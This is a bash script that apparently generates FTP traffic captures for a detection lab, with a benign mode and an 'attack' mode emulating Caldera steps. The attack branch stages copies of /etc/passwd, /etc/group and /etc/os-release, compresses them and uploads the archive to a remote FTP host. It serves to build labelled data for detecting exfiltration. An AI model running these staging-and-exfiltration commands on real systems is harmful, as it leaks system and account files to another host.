#!/bin/bash
# One branch per trace (MODE = trace name without .pcap); an unknown mode fails.
set -u
host="$1"; mode="$2"
sleep 4
VIP=$(getent hosts "$host" | awk '{print $1}')
echo "victim=$VIP mode=$mode"
cd /tmp
case "$mode" in
  attack)   # Caldera stockpile emulation: Create staging dir -> stage files -> "Compress staged directory" (300157e5) -> "Exfil Compressed Archive to FTP Server" (d754878c), linux/sh commands verbatim with facts filled in
    for paw in kxqvwd pmtrza; do
      mkdir -p /tmp/$paw/staged && cp /etc/passwd /etc/group /etc/os-release /tmp/$paw/staged/
      tar -P -zcf /tmp/$paw/staged.tar.gz /tmp/$paw/staged && echo /tmp/$paw/staged.tar.gz
      LocalFile="/tmp/$paw/staged.tar.gz";
      RemoteName="$(date '+%Y%m%d%H%M%S')-exfil-$paw-$(basename $LocalFile)";
      curl -T /tmp/$paw/staged.tar.gz ftp://$VIP/$RemoteName --user labuser:'labpass' || exit 1
      sleep 2
    done ;;
  benign)   # ordinary FTP use: upload a report and a dated backup, list, download
    echo "quarterly report" > report-q4.txt; tar -zcf backup-20261205.tar.gz /etc/hostname 2>/dev/null
    curl -sS -T report-q4.txt ftp://$VIP/report-q4.txt --user labuser:labpass || exit 1
    curl -sS -T backup-20261205.tar.gz ftp://$VIP/backup-20261205.tar.gz --user labuser:labpass || exit 1
    curl -sS ftp://$VIP/ --user labuser:labpass || exit 1
    curl -sS -o /dev/null ftp://$VIP/report-q4.txt --user labuser:labpass || exit 1 ;;
  *) echo "Error: mode '$mode' has no branch in gen.sh" >&2; exit 2;;
esac
